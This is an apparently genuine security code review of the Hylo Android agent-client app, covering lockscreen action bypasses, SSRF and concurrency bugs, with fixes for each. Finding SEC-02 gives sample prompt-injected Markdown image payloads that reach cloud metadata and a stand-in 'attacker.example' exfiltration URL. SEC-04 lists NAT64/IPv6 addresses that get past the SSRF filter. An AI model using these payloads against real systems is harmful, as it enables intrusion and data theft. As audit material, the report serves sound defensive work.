# Hylo (`v1.8.2`) Full Repository Code Review

*Date:* `2026-12-18`  
*Target:* `Hylo` (`app.pixelmark.hylo`, `HEAD` `09fce82`, tag `v1.8.2`, `versionCode = 14`)  
*Scope:* All 7 Gradle modules (`146` production Kotlin files / `106,388` LOC, `68` test Kotlin files / `34,713` LOC, Android manifests, XML resources/widgets, Gradle/R8 build scripts, and Play Store / privacy / OSS documentation)

---

## 1. Executive Summary & Module Scorecard

Hylo is an unusually ambitious and well-engineered native Android codebase. Across ~141k lines of Kotlin, the repository exhibits strong foundational security and design discipline: zero `GlobalScope` or `runBlocking` calls in production code, zero bare `OkHttpClient()` bypasses, hardware-backed Android Keystore AES-256-GCM encryption with atomic file writes, strict `@ExperimentalMaterial3ExpressiveApi` quarantine in a single file, mathematical WCAG HCT contrast clamping, pure-Compose Markdown/LaTeX/GenUI engines (zero WebViews), constant-time internal `PendingIntent` verification, and 100% Room v1–v5 schema migration parity.

At the same time, rapid multi-wave feature expansion (`v1.0` through `v1.8.2`) has introduced **1 Critical**, **21 High**, **18 Medium**, and **10 Low** issues concentrated around **lockscreen notification action security**, **untrusted media/SSRF edge cases**, **cross-session / cross-host async state races**, **unbounded untrusted LLM/file memory growth**, **cold-start background worker/notification lifecycle bugs**, and **Google Play `remoteMessaging` FGS policy / AGP-SDK 37 R8 compatibility**.

### Module Health Overview

| Module | Prod LOC | Test LOC (Tests) | Overall Health | Primary Strengths | Top Risk Hotspots |
| :--- | ---: | ---: | :---: | :--- | :--- |
| `:core:security` | 1,547 | 755 (15) | **Strong** | AES-256-GCM vault + AAD + invalidation recovery, RFC 8252 `127.0.0.1` PKCE, private-IP cleartext guard | Non-atomic `CredentialVault` default RMW helpers (`MED-02`) |
| `:core:protocol` | 7,152 | 2,328 (41) | **Strong** | Tolerant `HyloJson` & `Flexible*` serializers, pervasive `toString()` secret masking | Multi-token HTML `autocomplete` & URL/text gaps in `BrowserRecordRedactor` (`MED-01`), `"null"` vs `JsonNull` (`LOW-05`) |
| `:core:database` | 2,016 | 1,300 (14) | **Very Strong** | Exact Room `1..5` migration parity, `PRAGMA foreign_keys = ON` on `BundledSQLiteDriver`, DataStore corruption handler | Unscoped `pinnedTodayBoardId` / `cachedLivingBriefJson` surviving host removal (`APP-05`, `LOW-03`) |
| `:core:designsystem` | 6,558 | 1,480 (27) | **Good** | Strict M3E quarantine, AAA/AA HCT contrast engine, zero-jitter `GoogleSansFlex` variable type, idle-safe glass | `O(2^d)` nested `IntrinsicSize` & unbounded matrix grid in `HyloLatexMath` (`GEN-04`), 120Hz glass trailing frame (`MED-10`) |
| `:core:network` | 8,676 | 6,476 (61) | **Good (Concurrency Gaps)** | Zero-redirect bearer protection, 100% `HttpUrl.Builder` paths, singleflight token refresh, bounded RPC awaits | Multi-question `clarify.respond` data loss (`NET-01`), `_events` overflow drops (`NET-02`), closing-socket & `BrowserStreamClient` epoch races (`NET-03`, `NET-04`) |
| `:core:genui` | 12,352 | 2,344 (31) | **Good (Parser/Memory Gaps)** | Pure-Kotlin bounded formula evaluator, `actsBeforeTheModel` prompt filter, reading-order board ownership | Memoized `Include` DAG OOM (`GEN-01`), uncapped block/chart arrays (`GEN-02`), slider `Float` overflow crash (`GEN-03`), `remoteStateMirror` clobber (`MED-08`) |
| `:app` | 68,087 | 20,030 (214) | **Needs Targeted Hardening** | Crash-durable outbox, EXIF-stripping image encoder, 2-step approval arming, signed intents, 16 KB ELF alignment | Lockscreen unauthenticated actions (`SEC-01`), `GatewayMediaLoader` proxy/origin bypass (`SEC-02`), `DraftSkillReviewSheet` `FLAG_SECURE` (`SEC-03`), cross-session/host races (`APP-01..05`), cold-start notification/sync bugs (`SYS-02`, `SYS-03`), Play FGS policy (`SYS-01`) |

### Finding Count by Severity

| Severity | Count | Release / Operational Guidance |
| :--- | ---: | :--- |
| **`CRITICAL`** | **1** | Fix immediately before Play Store release or untrusted physical-device use (`SEC-01`). |
| **`HIGH`** | **21** | Prioritize in a dedicated hardening release (`v1.8.3`) — covers security boundaries, silent user data loss, Compose `LazyColumn` crashes, and Play Console / R8 blockers. |
| **`MEDIUM`** | **18** | Address in near-term polish waves — covers edge-case races, streaming jank, rotation state retention, widget clipping, and license notices. |
| **`LOW`** | **10** | Defense-in-depth, minor UX/A11y polish, and CI/build velocity improvements. |

---

## 2. Verified Architectural Strengths Worth Preserving

1. **Hardware-Backed Credential Vault & Comprehensive Secret Redaction (`:core:security`, `:core:protocol`):**
   - `KeystoreCredentialVault.kt:38-84, 245-323` uses a 256-bit `AndroidKeyStore` AES-GCM master key with `setRandomizedEncryptionRequired(true)`, versioned AAD (`"hylo-credential-vault-v1"`), `context.noBackupFilesDir` storage, `fd.sync()` + `ATOMIC_MOVE` persistence, and automatic clean wipe on `KeyPermanentlyInvalidatedException` / `AEADBadTagException`.
   - Every token-, header-, verifier-, env-, and base64-bearing DTO across `:core:protocol`, `:core:security`, `:core:network`, and `:app` masks sensitive fields in `toString()`, and only a single production `Log.w` call exists in the entire repo (`NetworkModule.kt:57`, logging only `throwable::class.java.simpleName`).
2. **Three-Layer Private-IP Cleartext & Zero-Redirect Bearer Protection (`:core:security`, `:core:network`):**
   - `EndpointSecurityValidator.kt:62-365` + `CleartextEndpointOkHttp.kt:41-158` validate cleartext opt-in pre-flight, at connect-time DNS lookup (`CleartextEnforcingDns`, closing DNS-rebinding TOCTOU windows and requiring *all* resolved records to be private), and on pooled sockets (`CleartextPeerVerificationInterceptor`).
   - All gateway and portal OkHttp clients enforce `followRedirects(false)` and `followSslRedirects(false)`, ensuring `Authorization: Bearer` never leaks across HTTP redirects, and 100% of REST endpoints build URLs via `HttpUrl.Builder.addPathSegment` / `addQueryParameter`.
3. **Share Sheet Confused-Deputy & Internal Intent Signing (`:app/system`):**
   - `HyloSystemIntents.kt:111-141, 536-550` verifies a 256-bit `EXTRA_INTERNAL_TOKEN` via `MessageDigest.isEqual` on all internal actions and blocks `file://` and multi-user `<userId>@app.pixelmark.hylo*` URIs on external `ACTION_SEND` / `ACTION_SEND_MULTIPLE` shares before presenting an explicit confirmation dialog (`MainActivity.kt:348-437`).
4. **Crash-Durable Outbox, EXIF Stripping & Two-Step Guardrail UX (`:app/ui/chat`, `:app/ui/agents`):**
   - `ChatThreadViewModel.kt:2104-2382` persists prompts in Room (`PendingSubmissionEntity`) before RPC dispatch and restores failed non-admitted drafts cleanly.
   - `ImageAttachmentEncoder.kt:126-205` two-pass decodes (`inSampleSize`), applies EXIF orientation via `Matrix`, and re-encodes fresh pixel streams—stripping GPS/camera EXIF metadata automatically.
   - `ServerRequestDeck.kt:366-378, 560-578` guards permanent `"Always"` approvals with a 2-step arming state, 400 ms monotonic double-tap guard, and 4 s auto-disarm, while `ApprovalRulesSheet.kt:320-387` enforces the non-editable Tier-0 floor.
5. **Quarantined Material 3 Expressive Design System & Pure-Kotlin Formula/Math Engines (`:core:designsystem`, `:core:genui`):**
   - `@ExperimentalMaterial3ExpressiveApi` is strictly confined to `ExpressivePrimitives.kt`, `HyloPaletteEngine` mathematically enforces WCAG AAA (`>= 7.0:1`) light containers and WCAG AA (`>= 4.5:1`) dark/AMOLED pairs, and `GenUiFormulaEvaluator` enforces strict length (`300`), recursion (`30`), and operation (`5,000`) budgets with zero `ScriptEngine` or `WebView` surface.
6. **100% Room v1–v5 Schema Parity & 16 KB Native Page Alignment (`:core:database`, `:app`):**
   - Room `MIGRATION_1_2` through `MIGRATION_4_5` match exported `1.json`–`5.json` column-for-column and index-for-index with `PRAGMA foreign_keys = ON` verified in KSP-generated `HyloDatabase_Impl.onOpen`, and all 12 bundled `.so` binaries in `app-release.apk` pass `zipalign -c -P 16 -v 4` with `0x4000` `PT_LOAD` alignment.

---

## 3. Prioritized Findings

### CRITICAL Severity

#### [CRITICAL] SEC-01. Lockscreen notification actions (`Approve once`, `Deny`, `Clarify Reply`, `Quick Reply`) execute over a locked keyguard without `setAuthenticationRequired(true)`, and notifications omit `publicVersion` lockscreen redaction
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/system/notifications/HyloLiveUpdateManager.kt:1824-1869, 1894-1915, 1972-2049, 2084-2126`; `app/src/main/kotlin/app/pixelmark/hylo/system/notifications/HyloNotificationActionReceiver.kt:105-190`
- **Category:** Security & Privacy (Physical / Lockscreen Access Control)
- **Evidence:**
  ```kotlin
  // HyloLiveUpdateManager.kt:2024-2025 — 3-arg addAction defaults authenticationRequired = false
  builder.addAction(0, "Approve once", approveIntent)
  builder.addAction(0, "Deny", denyIntent)

  // HyloLiveUpdateManager.kt:2055-2060 (Clarify) & 2095-2100 (Quick Reply -> prompt.submit)
  NotificationCompat.Action.Builder(0, "Reply", replyPendingIntent)
      .addRemoteInput(remoteInput)
      .setAllowGeneratedReplies(false)
      .build()
  ```
  All inline actions dispatch to `PendingIntent.getBroadcast(...)` (`HyloNotificationActionReceiver`) without `.setAuthenticationRequired(true)`. Simultaneously, none of the four notification builders (`buildLiveUpdateNotification`, `buildApprovalNotification`, `buildBackgroundReplyNotification`, `buildStatusAlertNotification`) set `.setVisibility(NotificationCompat.VISIBILITY_PRIVATE)` with a sanitized `.setPublicVersion(...)`, exposing `payload.params.command.take(96)`, clarify prompts, internal browser handoff origins, subagent goals, and up to 240 chars of assistant replies on the lockscreen by default.
- **Impact:** Unlike `PendingIntent.getActivity` (which stops behind the keyguard), Android delivers `PendingIntent.getBroadcast` notification actions **immediately while the device is locked** unless `setAuthenticationRequired(true)` (API 31+ / AndroidX Core) is set. Anyone with brief physical access to a locked phone can view pending shell commands and assistant replies on the lockscreen, **approve pending tool/command executions (`approval.respond`)**, or **submit arbitrary `RemoteInput` prompts (`prompt.submit`) into an active remote Hermes Agent session without unlocking the device**.
- **Recommendation:**
  1. Build every inline broadcast action (`Approve once`, `Deny`, `Clarify Reply`, `Quick Reply`) with `NotificationCompat.Action.Builder(...).setAuthenticationRequired(true).build()`.
  2. Set `.setVisibility(NotificationCompat.VISIBILITY_PRIVATE)` paired with a generic `.setPublicVersion(...)` notification (`"Action required in Hylo"`, `"New reply in Hylo"`, `"Agent turn active"`) across all four notification builders.

---

### HIGH Severity — Security, Auth & Privacy

#### [HIGH] SEC-02. `AuthenticatedGatewayMediaLoader` omits `&& samePairedOrigin` on `/api/media` and auto-proxies unvalidated external/private URLs via `/api/media/proxy` even when Link Previews are disabled
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/GatewayMediaLoader.kt:153-217`; `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/MarkdownContent.kt:648-654, 964-995`
- **Category:** Security & Privacy (SSRF & Prompt-Injection Exfiltration)
- **Evidence:**
  ```kotlin
  // GatewayMediaLoader.kt:187-200
  val samePairedOrigin = sourceHttpUrl != null &&
      pairedHttpUrl != null &&
      sourceHttpUrl.scheme.equals(pairedHttpUrl.scheme, ignoreCase = true) &&
      sourceHttpUrl.host.equals(pairedHttpUrl.host, ignoreCase = true) &&
      sourceHttpUrl.port == pairedHttpUrl.port
  if (remotePath != null) { // BUG: missing `&& samePairedOrigin`!
      restClient.getGatewayMediaDataUrl(machine, remotePath).dataUrl
  } else if (
      source.startsWith("https://", ignoreCase = true) ||
      (machine.allowPrivateCleartext && samePairedOrigin)
  ) {
      restClient.getGatewayMediaProxyDataUrl(machine, source).dataUrl
  }
  ```
  And at lines `155-159`, `source.startsWith("/api/media/proxy")` forwards `targetUrl` straight to `restClient.getGatewayMediaProxyDataUrl(machine, targetUrl)` with zero scheme or host validation.
- **Impact:**
  1. Any third-party image URL with path `/api/media?path=/some/server/path` (even `http://evil.example/api/media?path=...` when `allowPrivateCleartext == false`) bypasses `samePairedOrigin` and fetches the local file path from the user's paired Hermes Gateway.
  2. Prompt-injected Markdown images like `![x](/api/media/proxy?url=http://169.254.169.254/latest/meta-data/)` or `![x](https://192.168.1.1/admin)` trigger automatic authenticated `/api/media/proxy` fetches on render without `httpsOnly` or `isPublicPreviewHost` checks.
  3. Even when the user disables **"Link previews in chat"** to prevent automatic outbound network beacons from untrusted chat text, `MarkdownRemoteMediaBlock` unconditionally auto-proxies `![x](https://attacker.example/leak?data=...)` through the gateway on message render.
- **Recommendation:**
  - Require `if (remotePath != null && samePairedOrigin)` at `GatewayMediaLoader.kt:193`.
  - Validate `targetUrl` in both the `/api/media/proxy` branch and external `https://` branch via `GenUiSafetyFilter.sanitizeHttpUrl(url, httpsOnly = true)` and `isPublicPreviewHost(httpUrl.host)` (unless `samePairedOrigin && machine.allowPrivateCleartext`).
  - Respect the user's external link-preview / external-media preference before auto-fetching cross-origin Markdown images (show a tap-to-load placeholder when off).

#### [HIGH] SEC-03. `DraftSkillReviewSheet` omits `secure = true` on `HyloBottomSheet`, uses a non-recursive `Activity` cast, and persists reviewed draft Markdown to `savedInstanceState`
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/routines/TeachRoutineSheets.kt:337-358`; `core/designsystem/src/main/kotlin/app/pixelmark/hylo/core/designsystem/component/HyloExpressiveContainers.kt:640-666`
- **Category:** Security & Privacy (`FLAG_SECURE` & Ephemeral Secret Hygiene)
- **Evidence:**
  ```kotlin
  // TeachRoutineSheets.kt:337-358
  val hostView = LocalView.current
  EnforceWindowFlagSecure((hostView.context as? android.app.Activity)?.window)
  ...
  var skillMarkdown by rememberSaveable(draft.recordingId) { mutableStateOf(draft.skillMarkdown) }
  ...
  HyloBottomSheet(
      onDismissRequest = onDismiss, // Missing `secure = true`!
      sheetState = rememberBottomSheetState(...),
  ) {
  ```
- **Impact:** Unlike `SessionTokenSecureSheet` (`OnboardingScreen.kt:1084`), `SecretVaultSheet` (`ServerRequestDeck.kt:1140`), and `EnvSecretEditorSheet` (`ConfigAndEnvPane.kt:2928`)—all of which pass `secure = true` (`SecureFlagPolicy.SecureOn`) to `HyloBottomSheet` and unwrap `ContextWrapper` via `findActivity()`—`DraftSkillReviewSheet`:
  1. Defaults to `SecureFlagPolicy.Inherit`, which Compose Material 3 evaluates when instantiating the `ModalBottomSheet` dialog window *during composition*, **before** `EnforceWindowFlagSecure`'s `DisposableEffect` sets `FLAG_SECURE` on `Activity.window`—leaving the `ModalBottomSheet` dialog window without `FLAG_SECURE`.
  2. Fails to set `FLAG_SECURE` on `Activity.window` whenever `hostView.context` is wrapped in a `ContextWrapper`.
  3. Serializes `skillMarkdown` (a draft explicitly under user review for residual captured PII/secrets before saving) across Binder IPC into Android `system_server`'s `savedInstanceState` bundle via `rememberSaveable`.
- **Recommendation:** Pass `secure = true` to `HyloBottomSheet` in `DraftSkillReviewSheet`, centralize an `EnforceCurrentWindowsFlagSecure()` composable in `WindowSecureGuard.kt` that unwraps `ContextWrapper` *and* acquires `(LocalView.current.parent as? DialogWindowProvider)?.window`, and keep `skillMarkdown` in `remember(draft.recordingId)` (or ViewModel memory) rather than `rememberSaveable`.

#### [HIGH] SEC-04. SSRF blocklist bypass via NAT64 / IPv6 transition prefixes (`64:ff9b::/96`, `2002::/16`, `2001::/32`, `::ffff:0:0/96`) and `198.18.0.0/15` in `PublicOnlyDns` / `isPublicPreviewAddress`
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/ChatLinkPreviews.kt:138-193, 217-247`; `app/src/main/kotlin/app/pixelmark/hylo/coil/HardenedCoilImageLoader.kt:40-52`
- **Category:** Security & Privacy (Client-Side SSRF Guard)
- **Evidence:**
  `isPublicPreviewAddress` (shared by `ChatLinkPreviews` and `HardenedCoilImageLoader`'s `publicOnlyClient` for untrusted third-party URLs) validates IPv6 via a partial deny-list (`::1`, `::`, `::ffff:<v4>`, `::compat`, `fc00::/7`, `fe80::/10`, `ff00::/8`) ending in `return true`, and checks only the first two octets in `isPublicIpv4(b0, b1)`.
- **Impact:** On IPv6-only mobile carriers and enterprise Wi-Fi networks using DNS64/NAT64, an attacker-controlled domain returning an `AAAA` record in **`64:ff9b::/96`** (RFC 6052) or **`64:ff9b:1::/48`** (RFC 8215)—such as `64:ff9b::c0a8:0101` (`192.168.1.1`), `64:ff9b::6440:0001` (`100.64.0.1` Tailscale), or `64:ff9b::a9fe:a9fe` (`169.254.169.254`)—passes both `PublicOnlyDns` and `PublicOnlyPreviewNetworkInterceptor` and is translated by the network's NAT64 gateway directly to private IPv4 targets. 6to4 (`2002::/16`), Teredo (`2001:0000::/32`), SIIT (`::ffff:0:w.x.y.z`), and local TUN VPN ranges (`198.18.0.0/15`, common in Android Clash/Sing-box/Surge TUN proxies) also pass.
- **Recommendation:** Convert IPv6 checking in `isPublicPreviewAddress` to a **Global Unicast (`2000::/3`) allowlist**: after handling `::ffff:w.x.y.z` via 4-octet `isPublicIpv4`, require `(b0 and 0xE0) == 0x20` and explicitly reject `2001:0000::/32`, `2001:2::/48`, `2001:db8::/32`, and `2002::/16`; in `isPublicIpv4`, also reject `198.18.0.0/15`, `192.0.0.0/24`, `192.0.2.0/24`, `198.51.100.0/24`, and `203.0.113.0/24`.

---

### HIGH Severity — Protocol, WebSocket & Network Concurrency

#### [HIGH] NET-01. Canonical `clarify.respond` silently drops answers `2..N` and question IDs on multi-step clarification cards
- **Location:** `core/network/src/main/kotlin/app/pixelmark/hylo/core/network/GatewaySessionEngine.kt:478-500` (interacting with `SessionAndPromptModels.kt:153-173` and `ServerRequestDeck.kt:838-991`)
- **Category:** Protocol & Data Integrity
- **Evidence:**
  ```kotlin
  // GatewaySessionEngine.kt:482-485
  val answer = clarifyResult.answers
      ?.values
      ?.firstOrNull { !it.isNullOrBlank() }
      .orEmpty()
  ```
- **Impact:** `CanonicalPendingPrompt.toServerRequestPayload` projects multi-question `clarify.request` prompts into `ClarifyCard`'s `1 / N` multi-step wizard, which submits `ClarifyResult(answers = mapOf("q1" to "...", "q2" to "..."))`. Over `ServerRequestTransport.CanonicalControl`, `respondCanonicalControlPrompt` extracts only `.values.firstOrNull { !it.isNullOrBlank() }`, silently discarding answers `2..N` and all `qid` associations (and misattributing `q2`'s answer to `q1` if `q1` was left blank).
- **Recommendation:** Format multi-question `clarifyResult.answers` preserving all `(question/qid -> answer)` pairs (or send structured batch answers when `canonical_clarify_batch` is active) instead of `.values.firstOrNull()`.

#### [HIGH] NET-02. Shared 256-slot `_events` `MutableSharedFlow` overflow drops terminal/ephemeral events across secondary collectors and spawns unbounded coroutines
- **Location:** `core/network/src/main/kotlin/app/pixelmark/hylo/core/network/GatewaySessionEngine.kt:169-173, 1425-1516`
- **Category:** Concurrency & Event Reliability
- **Evidence:**
  `_events` is a single `MutableSharedFlow<GatewayEventEnvelope>(extraBufferCapacity = 256)` (`BufferOverflow.SUSPEND`) shared by 6 collectors (`ChatThreadViewModel`, `ChatsHubViewModel`, `AgentsStudioViewModel`, `RoutinesViewModel`, `HostControlViewModel`, `HyloLiveUpdateManager`). In `MutableSharedFlow`, `tryEmit` fails for **all** collectors whenever the **slowest** collector falls 256 frames behind during a `message.delta` / `agent.terminal.output` burst, falling back to `requestSnapshotReload(machineId, sessionId, ...)` (or `scope.launch { _events.emit(...) }` when `sessionId` is blank / `_snapshotReloadRequired` overflows).
- **Impact:**
  1. Only `ChatThreadViewModel` observes `snapshotReloadRequired`—the other 5 collectors miss dropped `MessageComplete` / `SessionTitle` / `SubagentActivity` events (leaving `ChatsHubViewModel` sessions stuck `isRunning = true` and suppressing `HyloLiveUpdateManager` completion alerts).
  2. Ephemeral events not stored in `session.transcript` (`BtwComplete`, `BackgroundComplete`, `Error` billing/surface notices, `Notice`, `TerminalClose`) are permanently lost even in `ChatThreadViewModel` because `updateSessionCursor` (`line 1427`) already advanced the replay watermark.
  3. Sustained overflow spawns an unbounded coroutine per dropped frame via `scope.launch { ...emit(...) }` (`lines 1504, 1513`), risking out-of-order delivery and duplicate reload storms.
- **Recommendation:** Separate high-rate streaming deltas (`MessageDelta`, `ReasoningDelta`, `ThinkingDelta`, `ToolProgress`, `AgentTerminalOutput`) from lifecycle/control/ephemeral events so delta backpressure never drops control events, and coalesce pending `SessionReloadSignal`s per `(machineId, sessionId)` via an in-flight set instead of spawning unbounded coroutines.

#### [HIGH] NET-03. Closing/superseded WebSocket lacks epoch/closed fence in `onMessage`, risks cross-machine `srq-*` ID collisions, and hangs in-flight RPCs for 15s on `disconnect()` / host switch
- **Location:** `core/network/src/main/kotlin/app/pixelmark/hylo/core/network/GatewaySessionEngine.kt:453-487, 581-672, 1622-1653, 2009-2012, 2226-2263`
- **Category:** Concurrency & WebSocket Lifecycle
- **Evidence:**
  - `closeActiveSocketQuietly` calls `webSocket.close(1000, ...)` without calling `socketContext.failAll(...)`.
  - `ActiveSocketContext.listener.onMessage` (`line 2227`), `handleIncomingServerRequest`, and `processAndEmitEvent` never check `closedFlag.get() != null` or `activeEpoch == epoch`.
  - `_pendingServerRequests` deduplicates and answers entries solely by `id` (`srq-1`, `srq-2`) without checking `entry.machineId == activeSession.machineId`.
- **Impact:**
  1. Frames arriving on a half-closed socket *after* `disconnect()` or `connect(newMachineId)` re-inject ghost `_pendingServerRequests` and phantom `_events` from the old host.
  2. Colliding `srq-1` IDs across two gateways can overwrite or send an approval response to the wrong machine's socket.
  3. On mobile network handoffs (Wi-Fi -> cellular) where TCP FIN/CLOSE hangs on a dead socket, tapping Reconnect or switching hosts leaves all in-flight `sendRpc` calls suspended for the full 15s `rpcTimeoutMs` instead of failing immediately.
- **Recommendation:** Store `(WebSocket, ActiveSocketContext(machineId, epoch))` atomically from socket creation, call `socketContext.failAll(...)` inside `closeActiveSocketQuietly`, return early in `onMessage` whenever `closedFlag.get() != null || activeEpoch != epoch`, and key/validate `_pendingServerRequests` by `(machineId, id)`.

#### [HIGH] NET-04. `BrowserStreamClient` listener lacks socket/epoch fencing (clobbering live state on re-`connect`), allocates binary frames before the 8 MiB size cap, and zeroes `imageBytes` concurrently with JNI `BitmapFactory`
- **Location:** `core/network/src/main/kotlin/app/pixelmark/hylo/core/network/BrowserStreamClient.kt:169-280, 382-395, 450-562` (with `LiveBrowserSheet.kt:171-227`)
- **Category:** Concurrency & Memory/Native Safety
- **Evidence:**
  - `onClosed` (`line 556`) calls `socketRef.compareAndSet(webSocket, null)` **and ignores the boolean return value**, overwriting `_state` with `BrowserStreamConnectionState.Closed` whenever `!isClosed.get()`. When `connect()` is called a second time on the same `BrowserStreamClient` (`isClosed.set(false)`), `socketA`'s async `onClosed` clobbers `socketB`'s live `Connected` state!
  - `onMessage(webSocket, bytes: ByteString)` (`line 459`) calls `bytes.substring(5).toByteArray()` with no size check before `LiveBrowserSheet.kt:199` checks `<= 8 MiB`.
  - `close()` (`line 386`) mutates `prevFrame?.imageBytes?.fill(0)` in-place on the caller thread while `LiveBrowserSheet.kt:203-216` may be reading that exact `ByteArray` on `Dispatchers.Default` inside native Skia `BitmapFactory.decodeByteArray`.
- **Recommendation:** Fence all `BrowserStreamClient` listener callbacks with a monotonic `connectionEpoch: AtomicLong`, reject `bytes.size > MAX_FRAME_BYTES` inside `onMessage` *before* allocating `toByteArray()`, and drop `latestFrame = null` on `close()` without mutating a published `ByteArray` concurrently with native decoding.

---

### HIGH Severity — GenUI, LaTeX & Memory/DoS Resilience

#### [HIGH] GEN-01. `IncludeExpansionBudget` memoization DAG amplification ("Billion Laughs" OOM) and container-depth truncation bug
- **Location:** `core/genui/src/main/kotlin/app/pixelmark/hylo/core/genui/state/GenUiBoardRepository.kt:371-470, 625-640`
- **Category:** DoS / Correctness (`:core:genui`)
- **Evidence:**
  `IncludeExpansionBudget.resolve` (`line 630`) returns memoized `resolvedByBoardId[blockId]` without counting toward `MAX_INCLUDE_FETCHES = 24` or enforcing any total expanded AST node limit, while `resolveIncludesRecursively` (`lines 378, 416-468`) increments `depth + 1` on layout containers (`Section`, `Row`, `Columns`, `Grid`, `Tabs`) as well as `Include`.
- **Impact:**
  1. **Exponential OOM:** A non-cyclic 6-board DAG (`b1..b6`, only 5 HTTP GETs `<= 24`, depth `5 < 6`) where `b6` has 20 blocks and each `b_i` includes `b_{i+1}` 20 times expands via `rebaseBlockKeys` into **`20^6 = 64,000,000` `GenUiBlock` instances**, crashing Hylo with `OutOfMemoryError`.
  2. **Silent `Include` truncation & cache poisoning:** An `Include` inside 5 nested layout containers hits `depth == 6` (`MAX_INCLUDE_DEPTH`) on its first include hop, strips nested `Include`s, and caches that truncated `ParsedGenUiBoard` in `resolvedByBoardId[includeId]` for the rest of the board load.
- **Recommendation:** Enforce a per-board total expanded block budget (e.g., `MAX_EXPANDED_BLOCKS = 256`), track `includeDepth` separately from layout container nesting depth, and never cache depth-truncated boards in `resolvedByBoardId`.

#### [HIGH] GEN-02. Unbounded array sizes in `GenUiBlockParser` (`response.blocks`, `Tabs` children, `Chart` `xLabels` & series points)
- **Location:** `core/genui/src/main/kotlin/app/pixelmark/hylo/core/genui/parser/GenUiBlockParser.kt:97, 456-467, 1054-1058, 1126-1197, 2221-2230`
- **Category:** DoS / UI Performance (`:core:genui`)
- **Evidence:** Unlike `Section` (`24`), `Grid` (`12`), `Row` (`6`), `Columns` (`4`), `SCATTER` (`200`), and `WATERFALL` (`30`), `parseResponse` (`response.blocks`), `parseTabs` (`rawChildren`), and `parseChart` (`xLabels`, `rangePoints`, and `doubleOrNullList("data")` for `LINE`/`BAR`/`HBAR`/`AREA`/`STACKED`/`COMBO`/`PIE`/`DONUT`/`HISTOGRAM`) apply **zero `.take(...)` bounds**, while `HermesGatewayRestClient.MAX_JSON_RESPONSE_BYTES` accepts up to `40 MiB`.
- **Impact:** An oversized or runaway LLM Living Board response allocates tens of thousands of eager non-lazy Compose nodes or Canvas path segments on the main thread, causing ANRs or OOMs.
- **Recommendation:** Cap `response.blocks.take(64)`, `parseTabs` `rawChildren.take(24)`, and chart `xLabels` / `rangePoints` / `doubleOrNullList` at `.take(200)`, and pass a tighter `maxBytes` (e.g., `1 MiB`) for GenUI REST endpoints.

#### [HIGH] GEN-03. Untrusted `Calculator` / `Form` Slider `Double -> Float` overflow throws uncaught `IllegalArgumentException`
- **Location:** `core/genui/src/main/kotlin/app/pixelmark/hylo/core/genui/ui/GenUiInteractiveAndPlanBlocks.kt:577-588, 724-750` (parsed at `GenUiBlockParser.kt:1936-1938, 2024-2031`)
- **Category:** Crash Resilience (`:core:genui`)
- **Evidence:** `parseForm` and `parseCalcInput` accept any `Double.isFinite()` (`±1.79e308`), which `GenUiFormBlockView` and `GenUiCalculatorBlockView` cast to `spec.min.toFloat()..spec.max.toFloat()`. Values exceeding `Float.MAX_VALUE` (`3.4e38`) become `±Float.INFINITY`, producing `NaN` inside Material 3 `Slider` and crashing `snapSliderValue` at `((raw - min) / step).roundToInt()` with `IllegalArgumentException("Cannot round NaN value.")`.
- **Recommendation:** Clamp slider `min`/`max`/`step` in `GenUiBlockParser` to finite UI-safe bounds (e.g., `[-1e12, 1e12]` with `max - min <= 1e12`) and guard `snapSliderValue` against non-finite inputs.

#### [HIGH] GEN-04. Exponential `O(2^d)` nested `IntrinsicSize` layout blowup, unbounded `\begin{matrix}` grid, and `Dp.Infinity` crash hazard in `HyloLatexMath`
- **Location:** `core/designsystem/src/main/kotlin/app/pixelmark/hylo/core/designsystem/component/HyloLatexMath.kt:688-695, 1300-1345, 2201-2215, 2259-2273, 2444, 2483, 2521, 2652, 2685, 2762`; `core/genui/src/main/kotlin/app/pixelmark/hylo/core/genui/ui/GenUiInlineText.kt:475-483`
- **Category:** UI Performance & Crash Resilience (`:core:designsystem`)
- **Evidence:**
  1. `RenderBlockLatexNode` nests `Modifier.width(IntrinsicSize.Max)` on every `Fraction`, `Radical`, and `Accent` and `Modifier.height(IntrinsicSize.Min)` on every `Radical`, `Delimited`, and `Matrix` up to `MAX_LATEX_DEPTH = 24`. In Compose, `d` nested `IntrinsicSize` modifiers trigger `O(2^d)` intrinsic measurement queries on leaf `Text` nodes.
  2. `parseLatexMath` and `parseEnvironment` enforce no total character cap, AST node cap, or `\begin{matrix}` row/column cap.
  3. `HyloMathBlockCard` (`line 2215`) and `RenderGenUiMathBlock` (`GenUiInlineText.kt:483`) pass `BoxWithConstraints.maxWidth` directly to `Modifier.widthIn(min = maxWidth)`, which throws `IllegalArgumentException` if composed under unbounded horizontal constraints (`maxWidth == Dp.Infinity`).
- **Recommendation:** Replace `IntrinsicSize` in `Fraction`/`Radical`/`Delimited`/`Accent` with single-pass custom `Layout` composables (`O(N)` measurement), cap LaTeX input (`4,096` chars), AST nodes (`512`), and matrix cells (`32 × 16`), and guard `if (constraints.hasBoundedWidth) maxWidth else Dp.Unspecified`.

#### [HIGH] HOST-01. Unbounded multi-MB inline Compose text rendering (`FileEditorSheet`, `GitDiff`, `SubagentTail`) and full-heap `ByteArray` buffering (`25–50 MiB`) on workspace file uploads
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/host/WorkspaceFilesGitPane.kt:643-699, 1076-1081`; `app/src/main/kotlin/app/pixelmark/hylo/ui/host/RuntimeAndMemoryPane.kt:519-524`; `app/src/main/kotlin/app/pixelmark/hylo/ui/host/HostControlViewModel.kt:596-663`; `core/network/src/main/kotlin/app/pixelmark/hylo/core/network/HermesGatewayRestClient.kt:611-624, 830-876`
- **Category:** Memory / ANR Resilience
- **Evidence:**
  1. `FileEditorSheet` loads the entire `FsReadTextResponse.text` (`MAX_JSON_RESPONSE_BYTES = 40 MiB`) into a single `OutlinedTextField` inside an unbounded `verticalScroll` `Column` (`WorkspaceFilesGitPane.kt:651, 678-686`), and hides `"Save"` when `file.truncated == true` (`line 699`) without setting `readOnly = true` or showing a warning banner. `GitManagerSubPane` (`activeDiffText`) and `SubagentsSubPane` (`tail.text`) similarly render uncapped strings in single `Text` nodes inside `verticalScroll`.
